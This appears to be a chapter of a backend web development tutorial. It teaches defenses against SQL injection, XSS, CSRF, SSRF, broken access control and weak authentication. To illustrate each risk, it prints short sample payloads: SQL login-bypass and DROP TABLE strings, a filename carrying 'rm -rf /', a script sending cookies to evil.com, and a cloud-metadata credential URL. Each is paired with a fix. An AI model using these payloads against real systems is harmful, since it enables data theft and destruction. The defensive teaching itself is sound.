# Part 19: Security

Systems aren't usually breached by mysterious geniuses — they're broken by a small handful of well-known vulnerabilities the developers didn't think about. SQL injection. A missing auth check. A guessable token. A leaked secret in Git history. Default credentials.

This part covers the most common backend vulnerabilities and the principles that prevent whole classes of bugs. We've already touched on auth in [Part 5](./part-05-auth.md), validation in [Part 6](./part-06-validation.md), and security headers in [Part 7](./part-07-middleware.md).

> **The goal is a mindset, not a checklist.** No app is ever fully secure — libraries evolve, languages evolve, attackers evolve. The point of this chapter is to make you paranoid about the code you write, so that every time user input enters the system you instinctively ask the right questions.

## Think like an attacker

Attackers don't care what framework, library, or language you use. They care about one question:

> **Where did the developer make an assumption?**

Every vulnerability below comes back to that. The developer assumed:

- The input from the user would be clean.
- The user was who they said they were.
- The request came from their own frontend.
- Nobody would open DevTools and tamper with parameters.
- Nobody would try the URL `/admin` directly.

Those assumptions feel reasonable under a deadline, and when you're in happy-path thinking ("the user will fill the form correctly and click the right buttons"). Attackers don't use your app the way you designed it. They poke at every boundary, modify every input, and guess every assumption.

## Data crossing boundaries

A single unifying idea ties most of this chapter together. **Almost every vulnerability is data crossing a boundary between contexts** — and being interpreted in the new context in a way the developer didn't expect.

Your backend speaks multiple languages at once:

- **SQL** — to the database.
- **HTML / CSS / JavaScript** — to the browser.
- **Shell / syscalls** — to the operating system.
- **HTTP / JSON** — to other services.

Each has its own grammar and special characters. When user input from one language (a form submission) is shoved into another language's context (an SQL query), and the receiver can't tell which parts are *data* and which parts are *code*, you have an injection vulnerability.

> **Every time you're about to write code that hands user input to another system, stop and ask three questions:**
> 1. Where is data crossing a boundary?
> 2. What am I assuming about this data?
> 3. What if my assumption is wrong?

If you make this a reflex, you'll avoid 99% of the vulnerabilities below before they're ever written.

## OWASP Top 10

OWASP maintains a [Top 10](https://owasp.org/Top10/) list of the most critical web application security risks. The 2021 edition:

1. Broken Access Control
2. Cryptographic Failures
3. Injection (SQL, NoSQL, OS, LDAP)
4. Insecure Design
5. Security Misconfiguration
6. Vulnerable and Outdated Components
7. Identification and Authentication Failures
8. Software and Data Integrity Failures
9. Security Logging and Monitoring Failures
10. Server-Side Request Forgery (SSRF)

It's the field's shared vocabulary. Read the full list.

## Injection

The most dangerous category, and the clearest example of *data-crossing-a-boundary*. Pattern: untrusted input is concatenated into a query/command/statement that an engine then interprets. The attacker engineers the input so that the engine reads part of it as code.

### SQL injection

Imagine a login handler that builds its query by string concatenation:

```python
# CATASTROPHIC
query = "SELECT * FROM users WHERE email = '" + email + "'"
cursor.execute(query)
```

**Happy path.** The user enters `alice@gmail.com`. The query becomes `SELECT * FROM users WHERE email = 'alice@gmail.com'`. One row returns, login succeeds. Everything looks fine.

**Attacker path (the classic login bypass).** They enter this as the email:

```
' OR '1'='1' --
```

The query now becomes:

```sql
SELECT * FROM users WHERE email = '' OR '1'='1' --'
```

Tracing through:

- The leading `'` closes the string literal the developer opened.
- `OR '1'='1'` adds a condition that's always true.
- `--` comments out the trailing `'` that would otherwise be a syntax error.

The `WHERE` clause evaluates to `FALSE OR TRUE` — **true for every row**. The query returns every user in the database. The attacker has just dumped the users table (password hashes, emails, addresses, payment fields) through a login form.

**Worse.** Instead of an `OR`, the attacker appends a second statement:

```
'; DROP TABLE users; --
```

```sql
SELECT * FROM users WHERE email = ''; DROP TABLE users; --'
```

Goodbye users table.

Other creative payloads: `UNION SELECT` to extract data from tables the endpoint doesn't touch (`payments`, `api_keys`); database-specific functions to read files from the server's filesystem; in some configurations, OS command execution through the DB. SQL injection remains one of the most destructive vulnerabilities because once you're in, the whole database is the attack surface.

#### The fix: parameterized queries

Parameterized queries (a.k.a. prepared statements) send the SQL **template** and the **values** to the database as separate arguments. The driver inserts the values into the placeholders on the database side, where they are purely treated as data — no character inside them is ever parsed as SQL.

```python
# CORRECT
cursor.execute("SELECT * FROM users WHERE email = %s", (email,))
```

Now if the attacker sends `' OR '1'='1' --`, the database looks for a user whose email is literally that 16-character string. It doesn't exist. Login fails. No injection possible.

Or with an ORM:

```python
session.query(User).filter_by(email=email).all()
```

This applies to **every** query — `LIKE`, `ORDER BY`, `LIMIT`, anything user-influenced. "But it's an internal admin endpoint" is not an excuse. The cost of parameterizing is zero; the cost of an injection is your whole database. Modern drivers and ORMs use parameterized queries by default — the only way to be vulnerable is to deliberately bypass them.

#### Second layer of defense: database-user privileges

Parameterized queries are the primary defense. A useful second layer: the DB user your app connects with should only have the permissions it actually needs. Specifically:

- **DML only** (`SELECT`, `INSERT`, `UPDATE`, `DELETE`) — not **DDL** (`DROP`, `ALTER`, `CREATE`).
- No `GRANT` rights.
- No access to tables it doesn't read from.

If concatenation ever slips back into the code and an attacker attempts `DROP TABLE users`, the database rejects it outright — the DB user doesn't have the privilege. Defense in depth.

### Dynamic identifiers

Parameters work for *values*, not *table or column names*. For "sort by an arbitrary column," use an **allowlist**:

```python
SORTABLE = {"id", "name", "created_at"}
sort_col = request.args.get("sort", "id")
if sort_col not in SORTABLE:
    raise BadRequest("invalid sort column")
cursor.execute(f"SELECT * FROM users ORDER BY {sort_col}")
```

### NoSQL injection

Same problem in MongoDB. If the user submits `{"name": "alice", "password": {"$gt": ""}}`, this matches "any password":

```python
# BAD
db.users.find_one({"name": request.json["name"], "password": request.json["password"]})
```

Fix: validate types (must be a string, not a dict) and use the driver's safe constructors.

### OS command injection

```python
# CATASTROPHIC
os.system(f"convert {filename} -resize 200x200 thumb.jpg")
```

`filename = "x.jpg; rm -rf /"` ends badly.

Fix: use the array form (`shell=False` is the default), and avoid shelling out at all when possible:

```python
subprocess.run(["convert", filename, "-resize", "200x200", "thumb.jpg"], check=True)
```

### LDAP, XPath, header, log, template injection...

The pattern repeats. The defense: **never concatenate untrusted input into something that will be parsed.** Use the engine's parameterized API.

## Cross-Site Scripting (XSS)

Same root cause as SQL injection — **confusion between code and data** — but the boundary is now the user's browser instead of your database. If an attacker can get JavaScript to execute inside another user's browser in *your* site's context, that's an XSS vulnerability.

Why it's so dangerous: once JS runs in your origin, it can read everything on the page, steal cookies and localStorage (unless `HttpOnly`), make authenticated API calls as the victim, redirect to a phishing page, and rewrite the UI to trick the user.

The classic trigger: user input is reflected into HTML without escaping.

```python
# BAD
return f"<h1>Welcome, {name}!</h1>"
```

If `name = "<script>fetch('//evil.com?c='+document.cookie)</script>"`, the visitor's browser runs it.

Three subtypes:

- **Reflected** — input from this request gets echoed back immediately (search pages, error messages). Attacker sends the victim a crafted URL.
- **Stored** — input saved and rendered later (comments, profiles, display names). Worst of the three: affects every viewer.
- **DOM-based** — client JS reads input (from URL, `postMessage`, etc.) and writes it to the DOM unsafely — e.g. React's `dangerouslySetInnerHTML` (the name is literal warning) fed with unsanitized markdown-to-HTML.

Defenses (in order of importance):

- **Output encoding/escaping at render time.** Modern templating engines (Jinja2, React JSX, Django, Go `html/template`) escape by default. Don't disable it. Don't build HTML by `+` or `f"…"`.
- **Sanitize HTML you genuinely have to accept** (rich-text comments, markdown) — `bleach` (Python), DOMPurify (browser). Strip `<script>`, `on*` attributes, `javascript:` URLs.
- **`HttpOnly` cookies** so leaked JS can't read the session.
- **CSP** — [Content Security Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP). The server tells the browser *which* script sources are trusted, whether inline scripts are allowed, etc. **It is a last line of defense, not a fix** — if CSP is the only thing between you and RCE-in-the-browser, you've already lost. But when the first line slips, CSP can turn a critical into a non-event.

## CSRF

A logged-in user (cookie-authenticated) visits an attacker page that submits a request to your site. The browser attaches the cookie automatically; your site executes "transfer $1000 to the attacker."

```html
<!-- on evil.com -->
<form action="https://yourbank.com/transfer" method="POST">
  <input name="amount" value="1000">
  <input name="to_account" value="attacker">
</form>
<script>document.forms[0].submit()</script>
```

Defenses (use multiple):

- **CSRF tokens.** Server embeds a random token in forms / a JS-readable cookie; validates on every state-changing request. Cross-origin attackers can't read it.
- **SameSite cookies.** Set `SameSite=Lax` (default-modern) or `Strict`; browsers don't send the cookie on cross-site requests.
  - `Strict`: never sent cross-site, even on link clicks. Most secure, most disruptive.
  - `Lax`: sent on top-level navigations, not on cross-site form posts. Reasonable default.
  - `None` (with `Secure`): sent everywhere. Needs CSRF tokens too.
- **Custom headers** (e.g. `X-Requested-With`). Browsers don't send custom headers on simple cross-site requests; CORS preflight catches them.
- **Origin/Referer checks.** Reject state-changing requests where Origin doesn't match.

For pure JSON APIs consumed by SPAs that send tokens (not cookies), CSRF is largely irrelevant.

## SSRF

Your server fetches a URL from user input. The attacker points it at internal infrastructure.

```python
# BAD
def fetch_image(url):
    return requests.get(url).content
```

`url = "http://169.254.169.254/latest/meta-data/iam/security-credentials/"` returns AWS instance credentials to the attacker.

Defenses:

- **Allowlist** — only fetch from `cdn.example.com`, never arbitrary URLs.
- **Block private IPs and metadata endpoints** — `127.0.0.0/8`, `10.0.0.0/8`, `169.254.169.254`. Resolve once, then connect to the resolved IP (DNS rebinding defense).
- **Use IMDSv2** on AWS — requires a token; not accessible by accidental SSRF.
- **Run fetchers in network-isolated environments.**

SSRF used to be obscure; cloud metadata services made it suddenly very dangerous.

## Broken authentication

### Pragmatic advice: consider a managed auth provider

Before diving into the pitfalls: in production, **seriously consider using an auth provider** (Clerk, Auth0, WorkOS, Supabase Auth, Keycloak) instead of rolling your own.

A "real" auth system is not "issue a JWT and verify it." It's:

- Email/password **plus** 3-5 social providers (Google, GitHub, Apple, Microsoft) with OAuth redirect flows wired into both frontend and backend.
- Linking the OAuth identity to the existing email account so the user isn't duplicated when they switch sign-in methods.
- Stateful sessions with device listings, per-session revocation, "log out everywhere."
- Password reset, email verification, MFA, passkeys.
- Rate limiting, account lockout, breach-password checks.
- Audit logs and compliance posture.

That's weeks to months of developer time, plus ongoing security maintenance. Providers have teams thinking about this 24/7 and respond to new attacks faster than you can. Pay until your bill makes migration worthwhile; at that point you'll have revenue and budget to do it properly.

Even if you use a provider, you still need to understand the concepts below — to configure it correctly and integrate it securely.

### Password storage: plain text → hash → salted hash → slow hash

The evolution of password storage tells you exactly *why* industry best practice looks the way it does.

**Plain text.** Store the password as the user typed it. Disaster. Breaches happen — insider threats, third-party compromises, misconfigured S3 buckets. When your DB leaks, so does every user's password. Since ~70% of users reuse passwords across sites, you've handed the attacker those users' bank, email, and social-media accounts too. Never do this.

**Hashed.** A hash function takes any input and produces a fixed-length output, deterministically, in one direction only — you can go password → hash but not hash → password. Store the hash; at login, hash the submitted password and compare. Now a DB breach doesn't hand over plaintext passwords.

But there's a problem: hashes are deterministic. `hash("password123")` always produces the same output. Attackers precomputed huge **rainbow tables** mapping common passwords to their hashes. After a breach, they match your stored hashes against the rainbow table — any user with a common password is instantly cracked.

**Salted hash.** Generate a random per-user **salt** (a 16+ byte random string), store it alongside the hash, and hash `password || salt` instead of just `password`. Now two users with the same password have different hashes, and pre-computed rainbow tables are useless (the attacker would have to rebuild the table per-user, per-salt).

**Slow hash.** Modern GPUs compute **billions of SHA-256 hashes per second**. Even with salts, an attacker who's stolen the DB can brute-force common passwords offline in hours or days. The defense: use hash functions that are deliberately slow, parameterized by a **cost/work factor** — bcrypt, scrypt, and today's recommended default, **Argon2id**.

The trick: a 400ms hash is imperceptible to a legitimate user logging in once, but drops the attacker from a billion guesses per second to two or three. Brute-force timelines change from days to decades. Tune the cost factor so hashing takes ~100-500ms on your production hardware, and raise it every few years as hardware improves.

(See [Part 5](./part-05-auth.md) for language-specific examples.)

### Other common pitfalls

- **Weak password policies.** Use [zxcvbn](https://github.com/dropbox/zxcvbn) for strength checks and [Have I Been Pwned](https://haveibeenpwned.com) to reject known-breached passwords.
- **Tokens with no expiry.** A leaked token is forever. Short lifespans + refresh tokens.
- **Predictable session IDs.** Cryptographically random, ≥128 bits. 128 bits is more values than atoms in the observable universe — guessing is effectively impossible.
- **Insecure password reset flows.** Guessable tokens, no expiry, no rate-limiting. Single-use, time-boxed, high-entropy.
- **Account enumeration.** "Email not found" vs "Wrong password" tells the attacker which emails are registered. Return the same generic error for both.
- **Session fixation.** Issuing a session ID before login that survives login. Always rotate on login.
- **Missing MFA on sensitive accounts** — admins, finance, password resets.

### Sessions: what the server actually does on login

When the user authenticates successfully, the server does three things:

1. **Generate a cryptographically random session ID** (128-256 bits, from a CSPRNG — `secrets` in Python, `crypto/rand` in Go). Predictability here = session hijacking.
2. **Store the session server-side** (Postgres, Redis) with metadata: user ID, IP, user-agent, issued-at, expires-at. This is what makes revocation easy — delete the row and the session is dead.
3. **Send the session ID to the browser in a `Set-Cookie`** with `HttpOnly; Secure; SameSite=Lax` (more on cookie flags in the [Securing cookies](#securing-cookies) section below).

On each subsequent request, the browser sends the cookie back automatically. The server looks the ID up in its store, finds the associated user, and the request proceeds.

### Stateful vs stateless: an opinionated take

There are two shapes of session auth:

- **Stateful (server-side sessions).** The server stores the session; the client holds only an opaque ID.
- **Stateless (JWT).** The server signs a token that contains the claims; nothing is stored server-side.

JWTs feel attractive because they scale horizontally without a shared session store. But they come with real operational pain:

- **Revocation is hard.** You can't "delete" a JWT from the client. If a user's account is compromised and they ask you to log out everywhere, you can't — until the token expires naturally. Workarounds exist, none are clean:
  - **Blacklist.** Keep a server-side list of revoked tokens and check on every request. Congratulations, you now have state again.
  - **Short access tokens + refresh tokens.** Issue a 5-15 minute access token and a longer-lived refresh token. Limits the blast radius of a compromise to the access window. But now your client has to handle refresh flows, and the refresh token itself must be server-tracked to be revocable — again, state.
- **The payload is just base64, not encrypted.** Anyone who gets a JWT can read the claims. Don't put anything sensitive in there.
- **Storage on the client is a dilemma.** localStorage is readable by any JS, so XSS steals it. Cookies require `HttpOnly` — at which point you're back to a cookie-based session, minus the revocation story.

**Recommendation.** Prefer stateful sessions unless you have a concrete horizontal-scaling reason — and even then, a shared Redis covers the "multiple backends need the session" case just fine. Sessions are simpler, revocation is trivial, and the mental model fits most SaaS products. Use JWTs when the tradeoffs genuinely favor them (service-to-service tokens, very short-lived authz tokens from an identity provider), not by default.

If you do use JWTs: short access-token lifetimes, refresh-token rotation backed by server state, and `HttpOnly` cookies — not localStorage.

## Insecure deserialization

Some formats (pickle, Java serialization, PHP `unserialize`) construct objects of arbitrary classes — including ones with side effects in their constructors. An attacker who controls the bytes can execute code.

```python
# CATASTROPHIC
import pickle
data = pickle.loads(request.body)  # attacker-controlled bytes → RCE
```

Defenses:

- **Use safe formats**: JSON, MessagePack, Protobuf. They describe data, not code.
- **For richer formats, use safe loaders**: `yaml.safe_load`, never `yaml.load(...)`; signed payloads via HMAC; whitelisted classes in Java.
- **Schema-validate** deserialized data ([Part 6](./part-06-validation.md)).

## Broken access control

**Authentication** asks "who is this?". **Authorization** asks "what can they do?". Most auth*orization* bugs come from the same mistake: **checking permissions at the routing layer and then trusting every layer below**. Let's see why that's not enough.

A typical layered request flow:

```
request → routing (auth middleware) → handler → service → repository → DB
```

At the routing layer we run middleware like `require_auth` and `require_permission("read:invoice")`. The user is authenticated, they have the right permission bit, they pass through. We now feel safe — and that's the trap.

```python
# Handler
@app.get("/invoices")
def list_invoices(id: int):
    return invoice_repo.find_by_id(id)

# Repository
def find_by_id(id):
    return db.execute("SELECT * FROM invoices WHERE id = %s", (id,))
```

Authentication was checked. The permission `read:invoice` was granted — the user is allowed to read invoices *in general*. But which invoices? Passing `?id=42` returns invoice 42 regardless of who owns it. The frontend only showed the user their own invoices, so we assumed that's all they'd request. The attacker changes the URL and reads everyone's.

**The rule: authorization must be enforced at the point of data access, not just at the edge of the system.**

The fix is to push ownership into the query itself:

```python
def find_by_id(id, user_id):
    return db.execute(
        "SELECT * FROM invoices WHERE id = %s AND user_id = %s",
        (id, user_id),
    )
```

And plumb `user_id` through from the request context (never from a parameter the client controls). Do this for `SELECT`, `UPDATE`, and `DELETE`. The query returns "nothing" for invoices the user doesn't own.

### Two shapes of authorization attack

It helps to split authorization failures into two categories:

- **Horizontal** — the user stays at their privilege level but widens *sideways* into other users' data. Alice reads Bob's invoice, Bob's DMs, Bob's uploaded files. In the OWASP world this is **BOLA** (Broken Object-Level Authorization) or **IDOR** (Insecure Direct Object Reference).
- **Vertical** — the user escalates *upward* into higher-privilege functions. A regular member hits `/admin/invoices` and succeeds. This is **BFLA** (Broken Function-Level Authorization), often paired with **mass assignment** (setting `is_admin: true` in a user-update payload).

Horizontal attacks are prevented by ownership filters at the repository layer (above). Vertical attacks are prevented by **role checks in addition to permission checks** at the routing layer:

```python
@app.get("/admin/invoices")
@require_role("admin")          # vertical defense
@require_auth
def list_all_invoices():
    return invoice_repo.find_all()
```

"Security through obscurity" — assuming nobody will guess the admin URL — is not a defense. Anyone watching network traffic sees the URL immediately.

### 403 vs 404: don't confirm existence

When the user is authenticated but doesn't own the resource, a naive handler does:

```python
# LEAKS
order = db.get_order(order_id)
if order is None:
    raise NotFound()
if order.user_id != user.id:
    raise Forbidden()     # "this exists, but not yours" — enumeration leak
```

Returning 403 confirms the row exists. An attacker scripts `for id in range(100_000): GET /orders/<id>` and gets an enumerable list of every valid ID in the system, which feeds downstream attacks (social engineering, phishing support).

Prefer the ownership-filtered query so the handler can't tell the difference:

```python
# SAFE
order = db.execute(
    "SELECT * FROM orders WHERE id = %s AND user_id = %s",
    (order_id, user.id),
)
if order is None:
    raise NotFound()      # covers both "doesn't exist" and "not yours"
return order
```

The attacker can't distinguish "not mine" from "doesn't exist."

### Predictable IDs enable enumeration

Auto-increment integer IDs make enumeration trivial. Use UUIDs (or similarly unguessable identifiers) for resources whose existence or count you don't want to leak. This isn't a substitute for ownership checks — it just removes the "I can guess valid IDs" primitive.

### Mass-assignment

Vertical escalation's most common mechanical form:

```python
# BAD
user = User(**request.json)          # attacker sends {"is_admin": true}

# GOOD
user_data = UserCreateSchema().load(request.json)  # only declared fields pass
user = User(**user_data)
```

Validate at the boundary; reject unknown fields; never hydrate models directly from request bodies.

### A 4-point mitigation framework

When you're designing the authz for a new system, make sure all four are present:

1. **Centralize authorization logic.** A single `authz.can(user, "read", order)` (or similar) that every endpoint calls — not ad-hoc `if user.id == order.user_id` sprinkled through handlers. Easy to audit, easy to change policy in one place.
2. **Default deny.** If policy doesn't explicitly grant access, deny it. New endpoints and new resources should fail closed until someone writes a rule. Opposite — allow by default, deny the ones you remember — leaves every forgotten endpoint open.
3. **Test authorization specifically.** Not just "Alice can see her orders" (the happy path) but "Alice cannot see Bob's orders," "a member cannot hit `/admin`," "an unauthenticated request is rejected." Automated tests in CI — manual testing won't catch regressions.
4. **Audit logs.** Every sensitive-resource access (admin endpoints, PII reads, exports) logs who, what, when. Every failed authorization check logs as a security event. If someone is probing your system, you want to see it.

## Secure design principles

### Least privilege

Every component (user, service, process, key) gets the minimum access needed. Web server isn't root; DB user can't `DROP TABLE`; service A's key can't read service B. When something is compromised, the blast radius is small.

### Defense in depth

Layer controls. WAF catches injection — great. Prepared statements catch it — also great. DB user can't write system tables — even better. Each layer is fallible; together they're hard to defeat.

### Fail-secure

When something goes wrong, deny. Auth service is down? Deny. Permission check errored? Deny. Don't open up "to keep things working."

### Separation of duties

The person who deploys shouldn't approve. The system that holds keys shouldn't be the one that uses them. CI/CD credentials shouldn't be readable from prod.

### Security by default

Make the secure path the easy path. If safe defaults take ten lines of config to disable, they stay safe.

```python
def render_template(template, **vars):
    return jinja2.Environment(autoescape=True).from_string(template).render(**vars)
```

### Don't roll your own crypto

Cryptography is full of subtle traps. Use vetted libraries (`cryptography`, `crypto/*`, `tink`), vetted protocols (TLS, JWT with RS256, libsodium), and vetted patterns (HMAC for signing, AEAD for encryption). If you're implementing a stream cipher, stop.

## Input validation

Detail in [Part 6](./part-06-validation.md). For security:

- **Validate at the boundary.** Schema validation on every body, query, header.
- **Reject unknown fields** — avoids mass assignment.
- **Allowlists, not denylists.** "Only A–Z, 0–9, `-`" beats "no semicolons." Attackers find inputs you didn't think of.
- **Normalize before checking.** Unicode normalization, lowercase emails, trim. Otherwise `Admin`, `admin`, and `Aᴅᴍɪɴ` all bypass your "no admin" rule.

Sanitization is for content you must accept (rich text, file uploads): `bleach`, DOMPurify. Never roll your own.

## Rate limiting

Without rate limits, attackers can brute-force passwords, stuff credentials across accounts, enumerate IDs, scrape data, or straight-up DoS you. Auth endpoints deserve the strictest limits; public docs can be lenient. But a single flat limit isn't enough — a motivated attacker defeats any one layer. Stack three.

### Layer 1: per-IP

```python
@rate_limit(per="ip", limit="10/minute", endpoint="/login")
def login(): ...
```

Blocks naive automated attacks from a single source. Two real-world limitations:

- **Shared outgoing IPs** (corporate NAT, universities, mobile carriers) mean many legitimate users look like one address. Tune generously or you'll lock out real users.
- **Attackers rotate IPs.** Botnets, residential proxies, VPNs, cloud providers. A determined attacker easily has thousands of source IPs; per-IP limits don't touch them.

### Layer 2: per-account

```python
# After N failed logins for a given account, lock it temporarily.
# 5 failures in 15 minutes → 1-hour lockout.
```

Catches targeted brute-force of a specific user even if the source IPs rotate. Watch out for:

- **DoS-by-deliberate-lockout.** An attacker floods failed logins for your CEO's account to lock them out. Consider alerting the user via email instead of hard-locking, or lock briefly and escalate with CAPTCHA.
- **Credential stuffing.** The attacker isn't targeting one account — they have a list of leaked `email:password` pairs and tries each one *once* against your login. Per-account limits don't catch this because there's no repeat hit on the same account.

### Layer 3: global

```python
# System-wide cap on failed logins: e.g. 1000/min across all accounts.
# Past that threshold → alert + CAPTCHA-everyone + temporary IP blocklists.
```

Last line of defense against distributed attacks. Doesn't protect individual accounts, but it **tells you an attack is happening** — a sharp spike above the global baseline is a reliable signal for incident response (raise CAPTCHA requirements, block suspicious ASNs, flag for review).

### Combine with

- **CAPTCHA** once patterns look suspicious (hCaptcha, Cloudflare Turnstile).
- **Breached-password checks** (Have I Been Pwned k-Anonymity API) to reject known-compromised passwords at sign-up and reset.
- **Audit logging** of failures — fuel for your anomaly detection.

Implementation mechanics in [Part 7](./part-07-middleware.md). Operational discussion in [Part 17](./part-17-observability.md).

## Securing cookies

```
Set-Cookie: session=xyz123; HttpOnly; Secure; SameSite=Lax; Path=/; Max-Age=3600
```

- **`HttpOnly`** — JS can't read it. XSS can't steal the session.
- **`Secure`** — only over HTTPS.
- **`SameSite=Lax`** (or `Strict`) — CSRF protection.
- **`Path=/`** — limit scope.
- **`Max-Age`** — short lifetime.
- **Scope to a subdomain** (`.api.example.com`) where possible.

Don't store sensitive data *in* the cookie value (only an opaque session ID). At rest it's plain text on the user's disk.

## MITM and TLS

Without TLS, anyone on the network path can read and modify traffic. Always use HTTPS. Plus:

- **HSTS** (`Strict-Transport-Security: max-age=31536000; includeSubDomains; preload`) — browsers refuse HTTP for the next year. Submit to the [HSTS preload list](https://hstspreload.org/) for hardcoding in browsers.
- **Strong TLS config**: TLS 1.2+ (preferably 1.3), modern ciphers, no SSLv3/1.0/1.1. Use [Mozilla's SSL config generator](https://ssl-config.mozilla.org/).
- **Valid certificates**, auto-renewed (Let's Encrypt + Certbot, or your cloud's managed certs).
- **Internal traffic too.** mTLS for service-to-service is the gold standard.

## Vulnerable dependencies

Equifax (2017): an unpatched Apache Struts. Log4shell (2021): Log4j everywhere.

- **Dependency scanning** in CI: `pip-audit`, `npm audit`, `cargo audit`, Dependabot, Snyk, Trivy.
- **Pin** for reproducibility, **update regularly** for patches. Weekly automated PRs beat yearly mass migrations.
- **Minimize dependencies.** Each `npm install` brings hundreds of transitive packages.
- **Subscribe** to security advisories for major frameworks.

## Logging security events

A security event you don't see is one you can't respond to.

Log: login attempts (success/failure), password resets, permission denials, admin actions, sensitive resource access (PII reads, exports), rate-limit triggers, account lockouts.

Alert on: spiking login failures, password reset followed by login from a new geography, privilege escalation, unusual mass query patterns.

Keep these in a separate, more restricted stream than general application logs. Compliance often requires it. ([Part 17](./part-17-observability.md).)

## Secrets management

Don't:

- Commit secrets to Git (use `.gitignore`, scan with gitleaks).
- Log secrets.
- Pass secrets in URLs (they end up in proxy logs and browser history).
- Hard-code secrets in containers or config files.

Do:

- Use a secrets manager (AWS Secrets Manager, HashiCorp Vault, Doppler).
- Rotate on a schedule and after personnel changes.
- Use short-lived credentials where possible (IAM roles, OIDC federation).
- Audit secret access.

Detail in [Part 16](./part-16-configuration.md).

## A practical checklist

For any new endpoint:

- [ ] Input validated (type, format, length, allowlist).
- [ ] User authenticated.
- [ ] User authorized for this specific resource.
- [ ] Queries parameterized.
- [ ] Rate-limited.
- [ ] Errors don't leak details.
- [ ] Sensitive fields excluded from logs.
- [ ] Security headers set.
- [ ] Tests cover unauthorized-access cases.

For the system:

- [ ] HTTPS everywhere with HSTS.
- [ ] CSP set and tuned.
- [ ] Cookies HttpOnly, Secure, SameSite.
- [ ] Passwords with bcrypt/scrypt/Argon2.
- [ ] Sessions/tokens short-lived; rotated on login.
- [ ] Dependencies scanned in CI; patches applied weekly.
- [ ] Secrets in a manager, never in code.
- [ ] Security events logged and monitored.
- [ ] Backups exist, tested, restorable.
- [ ] Incident response plan exists.

## Common mistakes

- **Trusting client-side validation.** The browser is owned by the user. Validate again on the server.
- **Authorization in the UI but not the API.** Hidden buttons don't stop attackers; enforce in the backend.
- **403 vs 404 confusion.** 403 confirms a resource exists. Default to 404 when unauthorized.
- **No security tests.** Add "Alice cannot read Bob's order" tests.
- **Catch-all logging including request bodies.** Bodies contain passwords, tokens, PII.
- **Allowing arbitrary URLs in user input.** Webhook destinations, image fetchers — allowlist.
- **Long-lived API tokens with no scope.** Scope, expire, rotate.
- **Treating internal services as trusted.** "It's behind the firewall" — until someone gets a foothold. Authenticate service-to-service.
- **Database open to the internet.** It still happens. Bind to private networks.
- **No incident response plan.** Unprepared turns a contained incident into a public catastrophe. Practice tabletops.

## The security mindset: synthesis

Every vulnerability in this chapter — SQL injection, XSS, CSRF, SSRF, BOLA, mass assignment, command injection, deserialization bugs — is the same shape:

**Data crosses a boundary between trust zones and is reinterpreted on the other side in a way the developer didn't expect.**

- SQL injection: user text crosses into the SQL parser.
- XSS: user text crosses into the HTML/JS parser.
- Command injection: user text crosses into the shell interpreter.
- SSRF: user-controlled URL crosses into the server's network trust zone.
- BOLA: a user-supplied ID crosses into a query where the server's own `WHERE user_id = ...` should have been.

Every time you write code, ask:

1. **Where is data crossing a boundary?** Between systems, between privilege levels, between languages, between markup structures.
2. **What am I assuming about this data?** That it's a string, not an object. That it belongs to this user. That it came from our frontend. That it's shorter than 10MB.
3. **What if my assumption is wrong?**

Ask these three questions reflexively — during design reviews, during code reviews, while writing code — and you will avoid the overwhelming majority of vulnerabilities that hit production systems.

### Defense in depth, concretely

No single layer is perfect. Design so an attacker has to defeat multiple independent layers to do harm.

1. **Input validation at the boundary.** Schema, types, lengths, allowlist of characters. Whatever reaches your handler is already in a known-good shape.
2. **Parameterized operations.** Use APIs that separate structure from data — parameterized queries, argument arrays for subprocess, templating engines that auto-escape. Never concatenate user input into code.
3. **Authorization at the point of access.** Enforce ownership in the query itself, not two layers upstream.
4. **Security headers and policies.** CORS, CSP, HSTS, `HttpOnly`/`Secure`/`SameSite` — not primary defenses, but they limit blast radius when something slips.
5. **Monitoring and audit logs.** You can't respond to what you can't see. Log sensitive access, failed authz, anomalous patterns. Alert on the ones that matter.

An attacker has to beat *all* of them to cause damage. That's the whole idea.

### Going deeper

Two free resources worth serious time:

- **[PortSwigger Web Security Academy](https://portswigger.net/web-security)** — the makers of Burp Suite publish a comprehensive, lab-based curriculum covering SQL injection, XSS, CSRF, SSRF, OS command injection, authentication bugs, OAuth/JWT attacks, clickjacking, race conditions, and much more. Each topic has theory, interactive labs, and practical exploitation walkthroughs. It's the single best free resource on web security.
- **[OWASP Top 10](https://owasp.org/Top10/)** and the **[OWASP Cheat Sheet Series](https://cheatsheetseries.owasp.org/)** — the Top 10 is the field's shared vocabulary. The Cheat Sheets go deep on specific topics (Authentication, Session Management, Password Storage, REST Security, etc.) with current best practices.

> Security is not a checklist you complete. It's a mindset you cultivate — the reflex to ask, every time user input hits another system, "where did I make an assumption?"

## Exercises

1. Pick one endpoint. Walk through every OWASP Top 10 category and check vulnerability. For each, either explain why it's protected or write a test that exposes it (then fix it).

2. A user reports `?role=admin` on a URL gives them admin access. Without seeing your code: what's the likely bug, what category, and what's the right architectural fix? What automated test prevents regression?

3. Audit one Git repository for accidentally-committed secrets using `gitleaks` or `trufflehog`. Find one (or fabricate one). Walk through: rotate the secret, scrub it from history (or accept it's public), update the codebase, and prevent recurrence.

4. For one of your endpoints that returns a resource by ID, write the three authorization tests described in the 4-point framework: "owner can read," "non-owner gets 404 (not 403)," and "unauthenticated gets 401." Run them in CI.

When ready, continue to [Part 20: Scaling and Performance](./part-20-scaling.md).
